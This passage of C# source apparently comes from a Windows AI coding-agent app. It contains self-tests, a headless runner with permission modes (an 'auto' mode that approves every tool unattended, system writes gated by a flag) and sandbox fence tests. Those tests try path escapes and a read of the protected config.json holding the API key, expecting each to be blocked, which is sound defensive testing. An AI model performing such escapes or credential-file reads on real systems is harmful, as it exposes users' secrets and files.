                    && fc7[0].Arguments.TryGetValue("content", out c7) && (c7 as string) == "b",
                    "t7.dup-key-last-wins", c7 as string);

                // ---- T8：参数字典 → JsonObject 回灌 round-trip（重发上下文无重复键再生）----
                var jsonRt = WinAgent.Core.Llm.PiAi.PiAiMapper.ToJsonObject(dict1);
                int rtContentCount = 0;
                try
                {
                    using var d8 = JsonDocument.Parse(jsonRt.ToJsonString());
                    foreach (var p in d8.RootElement.EnumerateObject())
                        if (p.Name == "content") rtContentCount++;
                }
                catch { rtContentCount = -1; }
                check(rtContentCount == 1, "t8.roundtrip-unique-keys", "content×" + rtContentCount);

                var jsonSent = WinAgent.Core.Llm.PiAi.PiAiMapper.ToJsonObject(
                    WinAgent.Core.Llm.PiAi.PiAiMapper.CreateSentinelArguments());
                check(jsonSent.ToJsonString().Contains("__args_unparsed"), "t8.sentinel-roundtrip", jsonSent.ToJsonString());

                // ---- T5：HarnessConfig 死路径会话内剔除（不落盘删除）----
                var t5Root = Path.Combine(Path.GetTempPath(), "winagent-selftest-t5");
                try { Directory.Delete(t5Root, true); } catch { }
                Directory.CreateDirectory(t5Root);
                var live = Path.Combine(t5Root, "live-proj");
                Directory.CreateDirectory(live);
                var dead = Path.Combine(t5Root, "dead-proj");   // 故意不创建

                var cfgPath = Path.Combine(t5Root, "config.json");
                File.WriteAllText(cfgPath, MakeSelfTestConfig(live, dead, live));
                var before = File.ReadAllText(cfgPath);
                var cfgA = HarnessConfig.Load(cfgPath);
                check(File.ReadAllText(cfgPath) == before, "t5.load-no-autosave", "ApplyDefaults 无缺项时不应触发 Save");
                cfgA.DropMissingProjectsForSession();
                check(cfgA.Projects.Count == 1 && cfgA.Projects[0] == live, "t5.memory-filter", string.Join("|", cfgA.Projects));
                check(File.ReadAllText(cfgPath) == before, "t5.filter-not-persisted", "会话内剔除不得写回配置");
                check(cfgA.ActiveProject == live, "t5.active-kept", cfgA.ActiveProject);
                check(cfgA.SidebarSessionOrder != null && cfgA.SidebarSessionOrder.Count == 1, "t5.fields-survive", null);

                // 场景 2：ActiveProject 指向死路径 → ApplyDefaults 重选（搭车 Save 也不得删死路径）
                var cfgPath2 = Path.Combine(t5Root, "config2.json");
                File.WriteAllText(cfgPath2, MakeSelfTestConfig(live, dead, dead));
                var cfgB = HarnessConfig.Load(cfgPath2);
                check(cfgB.ActiveProject == live, "t5.active-reselect", cfgB.ActiveProject);
                var disk2 = File.ReadAllText(cfgPath2);
                check(disk2.Contains("dead-proj"), "t5.dead-preserved-on-disk", "搭车保存不得删除死路径配置");
                try { Directory.Delete(t5Root, true); } catch { }

                report.AppendLine("（mapper=" + mapper.Name + "，宿主=产品 exe 本体：net472 + System.Text.Json "
                    + typeof(JsonNode).Assembly.GetName().Version + "）");
            }
            catch (Exception ex)
            {
                failures++;
                report.AppendLine("FAIL exception " + ex);
            }

            var result = failures == 0 ? "RESULT=PASS" : "RESULT=FAIL (" + failures + " failures)";
            report.AppendLine(result);
            try { File.WriteAllText(outFile, report.ToString(), new System.Text.UTF8Encoding(true)); } catch { }
            Console.WriteLine(report.ToString());
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[selftest] " + result);
            Environment.Exit(failures == 0 ? 0 : 1);
        }

        /// <summary>构造 OpenAI chat.completions 的 tool_calls 增量 SSE data 行（JsonObject 序列化保证转义正确）。</summary>
        private static string MakeOpenAiToolDelta(string id, string name, string argsFragment)
        {
            var fn = new JsonObject();
            if (name != null) fn["name"] = name;
            fn["arguments"] = argsFragment;
            var tc = new JsonObject { ["index"] = 0 };
            if (id != null) tc["id"] = id;
            tc["function"] = fn;
            var delta = new JsonObject { ["tool_calls"] = new JsonArray(tc) };
            var chunk = new JsonObject
            {
                ["choices"] = new JsonArray(new JsonObject { ["delta"] = delta }),
            };
            return chunk.ToJsonString();
        }

        /// <summary>构造 Anthropic 的 event+data SSE 帧（该路径按 sse.Event 白名单过滤，event 行必需）。</summary>
        private static string MakeAnthropicSse(string eventName, JsonObject data) =>
            "event: " + eventName + "\ndata: " + data.ToJsonString() + "\n\n";

        /// <summary>构造 T5 用的完整 config.json（含 Agent 段，避免 ApplyDefaults 补缺触发 Save 干扰断言）。</summary>
        private static string MakeSelfTestConfig(string live, string dead, string active)
        {
            var cfg = new JsonObject
            {
                ["WorkingDir"] = live,
                ["Projects"] = new JsonArray(dead, live),
                ["ActiveProject"] = active,
                ["SidebarHiddenProjects"] = new JsonArray(),
                ["SidebarSessionOrder"] = new JsonObject { [live] = new JsonArray(1, 2) },
                ["Agent"] = new JsonObject
                {
                    ["ActiveModelId"] = "m1",
                    ["PermissionMode"] = "workspace-write",
                    ["Permissions"] = new JsonObject { ["RememberPatterns"] = new JsonArray() },
                    ["Models"] = new JsonObject
                    {
                        ["m1"] = new JsonObject { ["Name"] = "m1", ["Protocol"] = "openai-compatible",
                            ["BaseUrl"] = "http://x/", ["ApiKey"] = "k", ["ModelId"] = "m1" },
                    },
                },
            };
            return cfg.ToJsonString();
        }

        /// <summary>PiAiChatClient + FetchOverride 的离线 SSE 回放：枚举流并收集 FunctionCallContent。
        /// 不触网（Fetch 拦截），不拉起完整 AgentLoop（ChatClientFactory 无注缝，selftest 直接 new）。</summary>
        private static List<MEAI.FunctionCallContent> ReplayToolCallSse(string protocol, string baseUrl, string sseBody)
        {
            var config = new WinAgent.Core.Configuration.ModelConfig
            {
                Name = "selftest-model",
                Protocol = protocol,
                BaseUrl = baseUrl,
                ApiKey = "selftest-key",
                ModelId = "selftest-model",
            };
            var client = new WinAgent.Core.Llm.PiAi.PiAiChatClient(config)
            {
                FetchOverride = (req, ct) => Task.FromResult(new System.Net.Http.HttpResponseMessage(
                    System.Net.HttpStatusCode.OK)
                {
                    Content = new System.Net.Http.StringContent(sseBody, System.Text.Encoding.UTF8, "text/event-stream"),
                }),
            };
            var updates = new List<MEAI.ChatResponseUpdate>();
            var enumerator = client.GetStreamingResponseAsync(
                new[] { new MEAI.ChatMessage(MEAI.ChatRole.User, "hi") }, null, CancellationToken.None)
                .GetAsyncEnumerator();
            while (enumerator.MoveNextAsync().AsTask().GetAwaiter().GetResult())
                updates.Add(enumerator.Current);
            return updates.SelectMany(u => u.Contents.OfType<MEAI.FunctionCallContent>()).ToList();
        }

        private static void RunSmoke(string prompt)
        {
            int exit = 0;
            try
            {
                InitCommon();
                var model = Config.ResolveActiveModel();
                if (model == null || string.IsNullOrEmpty(model.ApiKey))
                {
                    Console.WriteLine("[smoke] FAIL: 没有可用模型（config.json 中条目未填 ApiKey）");
                    Environment.Exit(2);
                }
                Console.WriteLine($"[smoke] model={model.Name} url={model.BaseUrl} workDir={Config.WorkingDir}");

                var convId = ConversationStore.CreateConversation(model.ModelId, Config.WorkingDir);
                ConversationStore.AppendMessage(convId, new WinAgent.Core.Llm.ChatMessage { Role = "user", Content = prompt });

                var failed = false;
                var loop = new AgentLoop(
                    model, Config.Agent,
                    uiMarshal: a => { try { a(); } catch { } },
                    onText: t => Console.Write(t),
                    sessionWorkDir: Config.WorkingDir,
                    sessionConversationId: convId,
                    onToolStart: (callId, n, a2) => Console.WriteLine($"\n[tool] {n} {a2}"),
                    onToolResult: (callId, r, err) => { if (err) { failed = true; Console.WriteLine("[tool-err] " + r); } },
                    onError: e => { failed = true; Console.WriteLine("\n[error] " + e); },
                    onMessage: msg =>
                    {
                        try { ConversationStore.AppendMessage(convId, msg, isError: msg.IsToolError == true); }
                        catch { }
                    },
                    systemPromptOverride: CodingSystemPrompt.Build(Config.WorkingDir, model, Config.Agent),
                    toolSetOverride: HarnessToolSet.Build());

                var run = Task.Run(() => loop.Run(prompt, CancellationToken.None));
                if (!run.Wait(TimeSpan.FromSeconds(180)))
                {
                    Console.WriteLine("\n[smoke] FAIL: 超时（180s）");
                    exit = 3;
                }
                else if (failed)
                {
                    Console.WriteLine("\n[smoke] FAIL: 运行中出错（见上）");
                    exit = 4;
                }
                else
                {
                    Console.WriteLine("\n[smoke] OK");
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine("[smoke] FAIL: " + ex);
                exit = 5;
            }
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info($"[WinAgent] smoke exit={exit}");
            Environment.Exit(exit);
        }

        // ── 控制台接管 P/Invoke（P1 评审 C：GUI 子系统进程三出口分流）──
        private static class HeadlessConsole
        {
            [System.Runtime.InteropServices.DllImport("kernel32.dll", SetLastError = true)]
            public static extern IntPtr GetStdHandle(int nStdHandle);
            [System.Runtime.InteropServices.DllImport("kernel32.dll", SetLastError = true)]
            public static extern int GetFileType(IntPtr h);
            [System.Runtime.InteropServices.DllImport("kernel32.dll", SetLastError = true)]
            public static extern bool AttachConsole(uint dwProcessId);
            [System.Runtime.InteropServices.DllImport("kernel32.dll", SetLastError = true)]
            public static extern bool FreeConsole();
            [System.Runtime.InteropServices.DllImport("kernel32.dll", SetLastError = true)]
            public static extern int GetConsoleOutputCP();
            [System.Runtime.InteropServices.DllImport("kernel32.dll", SetLastError = true)]
            public static extern bool SetConsoleOutputCP(int codePage);

            public const int STD_OUTPUT_HANDLE = -11;
            public const int FILE_TYPE_CHAR = 2;
            public const uint ATTACH_PARENT_PROCESS = 0xFFFFFFFF;
        }

        /// <summary>--run 无头运行器（P1）。输出三出口：重定向管道/文件（继承句柄直写）、
        /// 交互控制台（AttachConsole 父进程 + SetOut 重绑——AttachConsole 不重绑 Console 缓存流）、
        /// 无控制台（--out 文件，UTF-8 带 BOM）。Console.OutputEncoding setter 在重定向/无控制台
        /// 下必抛 IOException（评审 C 实测）——一律走 Console.SetOut(StreamWriter+enc)。</summary>
        private static void RunHeadless(string[] args)
        {
            int exit = 2;
            string outFile = null;
            var outWriter = (System.IO.TextWriter)null;
            var attachedConsole = false;
            int restoreCp = 0;
            long convId = 0;   // try 内创建（958 一带）；0=未创建，finally 的 EndTurn 自然 no-op
            try
            {
                // ── 0. 控制台出口解析（先于任何输出；--out 显式给定时双写）──
                string explicitOut = null, gbk = null;
                for (int i = 0; i < args.Length - 1; i++)
                {
                    if (args[i] == "--out") explicitOut = args[i + 1];
                }
                foreach (var a in args) if (a == "--gbk") gbk = "1";

                var enc = gbk != null ? System.Text.Encoding.GetEncoding(936) : (System.Text.Encoding)new System.Text.UTF8Encoding(false);
                var sinks = new List<System.IO.TextWriter>();
                var h = HeadlessConsole.GetStdHandle(HeadlessConsole.STD_OUTPUT_HANDLE);
                int ft = (h == IntPtr.Zero || h == (IntPtr)(-1)) ? 0 : (HeadlessConsole.GetFileType(h) & 0xFFFF);
                if (ft == 1 || ft == 3)
                {
                    // 重定向（DISK/PIPE）：句柄继承有效，SetOut 直写（禁 OutputEncoding setter——重定向下必抛）
                    Console.SetOut(new System.IO.StreamWriter(Console.OpenStandardOutput(), enc) { AutoFlush = true });
                    sinks.Add(Console.Out);
                }
                else if (ft == HeadlessConsole.FILE_TYPE_CHAR)
                {
                    // 已有字符设备句柄（罕见）：直接重绑写出
                    Console.SetOut(new System.IO.StreamWriter(Console.OpenStandardOutput(), enc) { AutoFlush = true });
                    sinks.Add(Console.Out);
                }
                else if (HeadlessConsole.AttachConsole(HeadlessConsole.ATTACH_PARENT_PROCESS))
                {
                    attachedConsole = true;
                    // AttachConsole 不重绑 Console 缓存流：fresh OpenStandardOutput + SetOut
                    Console.SetOut(new System.IO.StreamWriter(Console.OpenStandardOutput(), enc) { AutoFlush = true });
                    sinks.Add(Console.Out);
                    if (gbk != null)
                    {
                        try { restoreCp = HeadlessConsole.GetConsoleOutputCP(); Console.OutputEncoding = System.Text.Encoding.GetEncoding(936); } catch { }
                    }
                }
                if (explicitOut != null) outFile = explicitOut;
                else if (sinks.Count == 0) outFile = Path.Combine(Path.GetTempPath(), "winagent-run.txt");
                if (outFile != null)
                {
                    outWriter = new System.IO.StreamWriter(outFile, false, new System.Text.UTF8Encoding(true)) { AutoFlush = true };
                    sinks.Add(outWriter);
                }
                Action<string> W = t => { foreach (var w in sinks) { try { w.WriteLine(t); } catch { } } };
                Action<string> Wn = t => { foreach (var w in sinks) { try { w.Write(t); } catch { } } };

                // ── 1. 参数解析 ──
                string prompt = null, project = null, mode = null, modelId = null;
                int timeoutSec = 600;
                bool allowSystem = false;   // --allow-system：SystemDomain 工具（OS 维护 P2）在 auto 档的显式开口
                for (int i = 0; i < args.Length; i++)
                {
                    if (args[i] == "--project" && i + 1 < args.Length) project = args[++i];
                    else if (args[i] == "--mode" && i + 1 < args.Length) mode = args[++i];
                    else if (args[i] == "--model" && i + 1 < args.Length) modelId = args[++i];
                    else if (args[i] == "--out" && i + 1 < args.Length) i++;
                    else if (args[i] == "--timeout" && i + 1 < args.Length && int.TryParse(args[i + 1], out var t)) { timeoutSec = t; i++; }
                    else if (args[i] == "--gbk") { }
                    else if (args[i] == "--allow-system") allowSystem = true;
                    else if (args[i].StartsWith("--", StringComparison.Ordinal))
                    {
                        W("[run] unknown argument: " + args[i]);
                        W("usage: WinAgent.exe --run \"<prompt>\" [--project <dir>] [--mode read-only|workspace-write|auto-edit|auto] [--model <id>] [--out <file>] [--timeout <sec>] [--gbk] [--allow-system]");
                        Environment.Exit(2);
                    }
                    else if (prompt == null) prompt = args[i];
                    else prompt += " " + args[i];
                }
                timeoutSec = Math.Max(30, Math.Min(timeoutSec, 3600));

                var validModes = new[] { "read-only", "workspace-write", "auto-edit", "auto" };
                if (mode != null && !validModes.Contains(mode))
                {
                    W("[run] invalid --mode: " + mode + " (valid: " + string.Join("|", validModes) + ")");
                    Environment.Exit(2);
                }
                if (string.IsNullOrEmpty(prompt))
                {
                    W("[run] prompt is required");
                    W("usage: WinAgent.exe --run \"<prompt>\" [--project <dir>] [--mode read-only|workspace-write|auto-edit|auto] [--model <id>] [--out <file>] [--timeout <sec>] [--gbk] [--allow-system]");
                    Environment.Exit(2);
                }
                mode = mode ?? "read-only";

                // ── 2. 初始化（--mode 必须显式接线 PermissionEvaluator 读的字段——评审 B BLOCKER）──
                InitCommon();
                if (!string.IsNullOrEmpty(project))
                {
                    if (!Directory.Exists(project)) { W("[run] --project directory not found: " + project); Environment.Exit(2); }
                    project = Path.GetFullPath(project);
                    Config.WorkingDir = project;
                    CodeTools.WorkingRoot = project;
                }
                else project = Config.WorkingDir;

                var model = Config.ResolveActiveModel();
                if (!string.IsNullOrEmpty(modelId))
                {
                    model = Config.Agent.Models.Values.FirstOrDefault(m =>
                        string.Equals(m.ModelId, modelId, StringComparison.OrdinalIgnoreCase)
                        || string.Equals(m.Name, modelId, StringComparison.OrdinalIgnoreCase));
                    if (model == null) { W("[run] model not found: " + modelId); Environment.Exit(2); }
                }
                if (model == null || string.IsNullOrEmpty(model.ApiKey))
                {
                    W("[run] FAIL: no usable model (config.json entry has no ApiKey)");
                    Environment.Exit(2);
                }
                // 运行时改档（不 Save 持久化）：evaluator 按此求值
                Config.Agent.PermissionMode = mode;
                // --allow-system 仅进程内置位（AgentConfig 该字段 [JsonIgnore] 不入盘）：
                // GUI 永无此开关，config.json 手改也不会带入
                Config.Agent.AllowSystemWrites = allowSystem;

                W("== WinAgent --run ==");
                W("model=" + model.ModelId + "  project=" + project + "  mode=" + mode + "  timeout=" + timeoutSec + "s"
                    + (allowSystem ? "  allow-system=yes" : ""));
                if (mode == "auto")
                    W("== MODE: FULL ACCESS (unattended) — all tools auto-approved, including recursive delete (delete tool AlwaysAsk is GUI-only). " +
                      "EXCEPT system-domain writes (os_service_set/os_task/os_reg_write/os_restore_point) which are DENIED unless --allow-system is passed ==");
                if (outFile != null) W("[run] output file: " + outFile);

                // ── 3. 运行（RunSmoke 骨架 + 差异项）──
                convId = ConversationStore.CreateConversation(model.ModelId, project);
                ConversationStore.AppendMessage(convId, new WinAgent.Core.Llm.ChatMessage { Role = "user", Content = prompt });
                ConversationStore.AutoTitle(convId, "[run] " + (prompt.Length > 54 ? prompt.Substring(0, 54) : prompt));

                var failed = false;
                var loop = new AgentLoop(
                    model, Config.Agent,
                    uiMarshal: a => { try { a(); } catch { } },
                    onText: t => Wn(t),
                    sessionWorkDir: project,
                    sessionConversationId: convId,
                    onToolStart: (callId, n, a2) => W("[tool] " + n + " " + a2),
                    onToolResult: (callId, r, err) =>
                    {
                        // read-only 档的 evaluator-Deny 不走权限回调（评审 B M4）——错误结果行补可见性
                        if (err)
                        {
                            var isDeny = r != null && (r.Contains("被拒绝") || r.Contains("denied") || r.Contains("blocked") || r.Contains("protected app-data") || r.Contains("outside the working"));
                            W((isDeny ? "[denied] " : "[tool-err] ") + (r != null && r.Length > 300 ? r.Substring(0, 300) + "…" : r));
                            failed = true;
                        }
                    },
                    onError: e => { failed = true; W("[error] " + e); },
                    onMessage: msg =>
                    {
                        try { ConversationStore.AppendMessage(convId, msg, isError: msg.IsToolError == true); } catch { }
                    },
                    // 权限显式回调（修 AgentLoop null→Allow 默认）：auto=Allow（记录），其余=Deny（记录）
                    onRequestPermission: (toolCallId, name, argsJson, reason, actionLabel) =>
                    {
                        // SystemDomain 拦截（OS 维护 P2，评审 P0 修订）：窄化到该类工具——auto 档的
                        // AUTO-ALLOW 之前拒掉系统域写，--allow-system 置位 AllowSystemWrites 后才走
                        // evaluator 放行链。窄化是刻意的：不改变 delete 等既有工具在 headless
                        // auto 的 FULL ACCESS 语义。
                        var attr = WinAgent.Core.Tools.ToolDispatcher.GetAttribute(name);
                        if (attr != null && attr.StrongAsk)
                        {
                            // StrongAsk（SQL 工作台 P1，2026-10-23）：无受控开口——headless 一律拒
                            //（SQL 写是 GUI 面板场景，--allow-system 不覆盖；工具本身另有
                            // "面板未连接"守卫，此处是纵深）。
                            W("[permission] DENIED (strong-ask domain) " + name + ": " + reason
                                + " — unattended database writes are not permitted in headless mode");
                            return Task.FromResult(PermissionPromptVerdict.Of(PermissionPromptResult.Deny));
                        }
                        if (attr != null && attr.SystemDomain && !Config.Agent.AllowSystemWrites)
                        {
                            W("[permission] DENIED (system domain) " + name + ": " + reason
                                + " — system-state writes require --allow-system");
                            return Task.FromResult(PermissionPromptVerdict.Of(PermissionPromptResult.Deny));
                        }
                        if (mode == "auto")
                        {
                            W("[permission] AUTO-ALLOW " + name + ": " + reason);
                            return Task.FromResult(PermissionPromptVerdict.Of(PermissionPromptResult.Allow));
                        }
                        W("[permission] DENIED " + name + ": " + reason);
                        return Task.FromResult(PermissionPromptVerdict.Of(PermissionPromptResult.Deny));
                    },
                    systemPromptOverride: CodingSystemPrompt.Build(project, model, Config.Agent),
                    toolSetOverride: HarnessToolSet.Build());

                CheckpointStore.BeginTurn(convId, "[run] " + prompt);
                var cts = new CancellationTokenSource();
                var run = Task.Run(() => loop.Run(prompt, cts.Token));
                var sw = Stopwatch.StartNew();
                if (!run.Wait(TimeSpan.FromSeconds(timeoutSec)))
                {
                    W("[run] timeout (" + timeoutSec + "s) — cancelling...");
                    try { cts.Cancel(); } catch { }
                    if (!run.Wait(TimeSpan.FromSeconds(10)))
                    {
                        // run_command 同步阻塞不听取消（评审 C）——硬退出兜底；在跑的 cmd 子树孤儿化
                        // （自身 ≤600s 上界）。manifest 无 endSha1，DiffWindow 按"轮未正常结束"呈现。
                        W("[run] worker did not stop within 10s after cancel — hard exit (orphaned child processes possible)");
                        try { ConversationStore.Shutdown(); } catch { }
                        Environment.Exit(1);
                    }
                    W("[run] cancelled before completion");
                    exit = 1;
                }
                else if (failed) { W("[run] completed with errors"); exit = 1; }
                else { W(""); W("[run] OK"); exit = 0; }
                W("[run] exit=" + exit + " elapsed=" + sw.ElapsedMilliseconds + "ms");
            }
            catch (Exception ex)
            {
                try { Console.Error.WriteLine("[run] FAIL: " + ex); if (outWriter != null) outWriter.WriteLine("[run] FAIL: " + ex); } catch { }
                exit = 1;
            }
            finally
            {
                try { CheckpointStore.EndTurn(convId); } catch { }
                BgTools.KillAll();   // 后台进程收尾（P4；headless 未启动 MCP，无需 Dispose）
                try { outWriter?.Flush(); outWriter?.Dispose(); } catch { }
                if (restoreCp != 0) { try { HeadlessConsole.SetConsoleOutputCP(restoreCp); } catch { } }
                if (attachedConsole) { try { HeadlessConsole.FreeConsole(); } catch { } }
                try { ConversationStore.Shutdown(); } catch { }
            }
            AppLogger.Info("[run] exit=" + exit);
            Environment.Exit(exit);
        }

        /// <summary>--difftest：P0 确定性自检。夹具在临时目录（RootOverride 重定向 checkpoints 根），
        /// 覆盖 LineDiff 断言、CheckpointStore 全链路（快照→改→回滚→字节一致、created 条目、
        /// endSha1 脏检出、超限 unrecoverable、轮数上限）、fs 工具围栏（写侧双禁区 + 读侧禁区）、
        /// DiffWindow 真实渲染（程序化计数断言）。报告 UTF-8 带 BOM，RESULT=PASS/FAIL。</summary>
        private static void RunDiffTest(string outFile)
        {
            var report = new System.Text.StringBuilder();
            int failures = 0;
            Action<bool, string, string> check = (cond, name, detail) =>
            {
                if (cond) report.AppendLine("PASS " + name + (detail != null ? "  " + detail : ""));
                else { failures++; report.AppendLine("FAIL " + name + (detail != null ? "  " + detail : "")); }
            };

            try
            {
                InitCommon();
                var fx = Path.Combine(Path.GetTempPath(), "winagent-difftest-fx");
                try { Directory.Delete(fx, true); } catch { }
                Directory.CreateDirectory(fx);
                var ckptRoot = Path.Combine(fx, "checkpoints");
                var workRoot = Path.Combine(fx, "work");
                Directory.CreateDirectory(workRoot);
                CheckpointStore.RootOverride = ckptRoot;

                // ---- 1. LineDiff ----
                var oldTxt = "line1\nline2\nline3\nline4\nline5\n";
                var newTxt = "line1\nline2 modified\nline3\nline4\nline5\nline6\n";
                var d = LineDiff.Compute(oldTxt, newTxt);
                check(d.Added == 2 && d.Removed == 1, "linediff.basic", "+2/-1 got +" + d.Added + "/-" + d.Removed);
                check(d.HunkCount == 1, "linediff.hunks", "expect 1 got " + d.HunkCount);
                check(!d.Degraded, "linediff.not-degraded", null);
                var same = LineDiff.Compute(oldTxt, oldTxt);
                check(same.Added == 0 && same.Removed == 0 && same.HunkCount == 0, "linediff.identical", null);

                var sbA = new System.Text.StringBuilder(); var sbB = new System.Text.StringBuilder();
                for (int i = 0; i < 300; i++) { sbA.Append("aaa-").Append(i).Append("\n"); sbB.Append("bbb-").Append(i).Append("\n"); }
                var dd = LineDiff.Compute(sbA.ToString(), sbB.ToString());
                check(dd.Degraded || (dd.Added >= 300 && dd.Removed >= 300), "linediff.big-d",
                    "degraded=" + dd.Degraded + " +" + dd.Added + "/-" + dd.Removed);

                // ---- 2. CheckpointStore 全链路 ----
                var f1 = Path.Combine(workRoot, "a.txt");
                File.WriteAllText(f1, "original content v1");
                CheckpointStore.BeginTurn(990001, "test turn label");
                CheckpointStore.SnapshotFile(f1);
                File.WriteAllText(f1, "modified in turn");
                var fNew = Path.Combine(workRoot, "created.txt");
                File.WriteAllText(fNew, "new file");
                CheckpointStore.NoteCreated(fNew);
                CheckpointStore.EndTurn(990001);
                var turns = CheckpointStore.ListTurns(990001);
                check(turns.Count == 1 && turns[0].Files.Count == 2, "ckpt.turns",
                    "turns=" + turns.Count + " files=" + (turns.Count == 1 ? turns[0].Files.Count : -1));
                var m0 = turns[0];
                var eA = m0.Files.First(f => f.OrigPath == f1);
                var eN = m0.Files.First(f => f.OrigPath == fNew);
                check(!eA.Unrecoverable && eA.EndSha1 != null, "ckpt.snapshot-entry", null);
                check(eN.Created && !eN.Unrecoverable, "ckpt.created-entry", null);
                check(!CheckpointStore.IsDirty(eA), "ckpt.clean-after-endturn", null);
                check(!CheckpointStore.IsDirty(eN), "ckpt.created-clean", null);

                var rr = CheckpointStore.Rollback(m0, new[] { f1, fNew }, forceDirty: false);
                check(rr.All(r => r.Restored), "ckpt.rollback-restored",
                    string.Join(",", rr.Select(r => r.Path + "=" + r.Restored + (r.Error ?? ""))));
                check(File.ReadAllText(f1) == "original content v1", "ckpt.rollback-bytes", null);
                check(!File.Exists(fNew), "ckpt.rollback-created-deleted", null);

                File.WriteAllText(f1, "changed after endturn");
                check(CheckpointStore.IsDirty(eA), "ckpt.dirty-detected", null);

                var prevMax = CheckpointStore.MaxFileBytes;
                CheckpointStore.MaxFileBytes = 10;
                var fBig = Path.Combine(workRoot, "big.txt");
                File.WriteAllText(fBig, "0123456789012345678901234567890123456789");
                CheckpointStore.BeginTurn(990002, "big file turn");
                CheckpointStore.SnapshotFile(fBig);
                CheckpointStore.EndTurn(990002);
                var t2 = CheckpointStore.ListTurns(990002);
                check(t2.Count == 1 && t2[0].Files[0].Unrecoverable, "ckpt.oversize-unrecoverable", null);
                CheckpointStore.MaxFileBytes = prevMax;

                var prevTurns = CheckpointStore.MaxTurnsPerSession;
                CheckpointStore.MaxTurnsPerSession = 3;
                for (int i = 0; i < 4; i++)
                {
                    var f = Path.Combine(workRoot, "cap" + i + ".txt");
                    File.WriteAllText(f, "v0");
                    CheckpointStore.BeginTurn(990003, "cap turn " + i);
                    CheckpointStore.SnapshotFile(f);
                    File.WriteAllText(f, "v1");
                    CheckpointStore.EndTurn(990003);
                }
                var capped = CheckpointStore.ListTurns(990003);
                check(capped.Count <= 3, "ckpt.session-cap", "turns=" + capped.Count + " (cap=3)");
                CheckpointStore.MaxTurnsPerSession = prevTurns;

                var found = CheckpointStore.FindTurn(990001, 1, "test turn label full input");
                check(found != null && found.Label == "test turn label", "ckpt.findturn-label", null);

                // ---- 3. fs 工具围栏 ----
                CodeTools.WorkingRoot = workRoot;
                CodeTools.DataRoot = DataDir;
                var wOutside = CodeTools.WriteFile(Path.Combine(fx, "outside.txt"), "x");
                check(wOutside != null && wOutside.Contains("outside the working directory"), "fence.write-outside", null);
                var wInside = CodeTools.WriteFile("inside.txt", "hello fence");
                check(wInside != null && !wInside.Contains("error"), "fence.write-inside", wInside);
                var dotDot = CodeTools.WriteFile("..\\escape.txt", "x");
                check(dotDot != null && dotDot.Contains("outside the working directory"), "fence.dotdot", null);
                // 真实 DataRoot（%AppData%\WinAgent）在 WorkingRoot 之外，写侧先命中第一条规则
                // （outside working directory）——同样拦截；此处再单独验证第二条规则（DataRoot
                // 嵌在 WorkingRoot 内时按禁区拒绝）与读侧禁区。
                var wData = CodeTools.WriteFile(Path.Combine(DataDir, "attack.txt"), "x");
                check(wData != null && (wData.Contains("protected app-data") || wData.Contains("outside the working directory")),
                    "fence.write-dataroot-real", null);
                var nestedData = Path.Combine(workRoot, "appdata");
                Directory.CreateDirectory(nestedData);
                CodeTools.DataRoot = nestedData;
                var wNested = CodeTools.WriteFile("appdata\\attack.txt", "x");
                check(wNested != null && wNested.Contains("protected app-data"), "fence.write-dataroot-nested", null);
                var rNested = CodeTools.ReadFile("appdata\\some.json");
                check(rNested != null && rNested.Contains("protected app-data"), "fence.read-dataroot-nested", null);
                CodeTools.DataRoot = DataDir;
                var rData = CodeTools.ReadFile(Path.Combine(DataDir, "config.json"));
                check(rData != null && rData.Contains("protected app-data"), "fence.read-dataroot", null);
                var rInside = CodeTools.ReadFile("inside.txt");
                check(rInside != null && rInside.Contains("hello fence"), "fence.read-inside", null);

                // ---- 3b. 文件编辑卡参数解析（工具卡"查看改动/打开文件"入口的纯逻辑真源）----
                var fea = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                check(WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("edit",
                    "{\"path\":\"src/a.cs\",\"oldString\":\"x\",\"newString\":\"y\",\"replaceAll\":false}", fea)
                    && fea.IsEdit && fea.Path == "src/a.cs" && fea.OldString == "x" && fea.NewString == "y",
                    "fileedit.parse-edit", fea.Path);
                // 命名对齐(2026-10-09):新参数名(file_path/old_string/new_string)优先路径哨兵
                var feaN = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                check(WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("edit",
                    "{\"file_path\":\"src/a.cs\",\"old_string\":\"x\",\"new_string\":\"y\"}", feaN)
                    && feaN.IsEdit && feaN.Path == "src/a.cs" && feaN.OldString == "x" && feaN.NewString == "y",
                    "fileedit.parse-edit-newkeys", feaN.Path);
                var fea2 = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                check(WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("write",
                    "{\"path\":\"b.txt\",\"content\":\"hello\",\"encoding\":\"utf-8\"}", fea2)
                    && !fea2.IsEdit && fea2.Path == "b.txt" && fea2.Content == "hello",
                    "fileedit.parse-write", fea2.Path);
                var fea3 = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                check(!WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("run_command", "{\"command\":\"x\"}", fea3),
                    "fileedit.reject-other-tools", null);
                var fea4 = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                check(WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("edit",
                    "not-json but {\"path\":\"weird name.txt\" inside", fea4) && fea4.Path == "weird name.txt",
                    "fileedit.fallback-path", fea4.Path);
                var editDiff = LineDiff.Compute("line-a", "line-b");
                check(editDiff.HunkCount >= 1 && editDiff.Removed == 1 && editDiff.Added == 1,
                    "fileedit.edit-diff", "+" + editDiff.Added + "/-" + editDiff.Removed);

                // ---- 3c. 编辑条目富标题（ZCode 式 +N −N，2026-10-05）----
                var feaR = new WinAgent.ChatWpf.UI.ChatMessageView.FileEditArgs();
                check(WinAgent.ChatWpf.UI.ChatMessageView.TryParseFileEditArgs("read",
                    "{\"path\":\"src/x.cs\",\"startLine\":1,\"maxLines\":100}", feaR)
                    && feaR.IsRead && !feaR.IsEdit && !feaR.IsWrite && feaR.Path == "src/x.cs",
                    "fileedit.parse-read", feaR.Path);
                int stA, stR;
                check(WinAgent.ChatWpf.UI.ChatMessageView.TryComputeFileEditStats("edit",
